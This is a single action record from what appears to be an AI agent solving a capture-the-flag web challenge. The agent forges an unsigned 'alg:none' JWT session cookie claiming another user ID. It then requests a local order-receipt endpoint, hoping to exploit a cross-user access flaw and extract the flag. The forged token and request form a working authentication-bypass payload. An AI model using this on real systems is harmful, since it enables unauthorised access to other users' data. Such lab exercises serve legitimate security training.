# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 构造标准alg:none JWT并用其访问已知订单receipt提取flag

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若返回200且内容非755字节则可能命中跨用户IDOR并获取flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\": \"http://127.0.0.1:32844/order/300123/receipt\", \"method\": \"GET\", \"headers\": \"Cookie: session=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyX2lkIjoxMDAzMX0.\", \"redirect-times\": 0, \"timeout\": 10, \"show-request\": \"yes\", \"keyword\": \"flag\"}","human_readable_thought":"构造标准alg:none JWT并用其访问已知订单receipt提取flag","identifier":"forge_alg_none_jwt_cross_user_receipt","next_movements":[]}
```

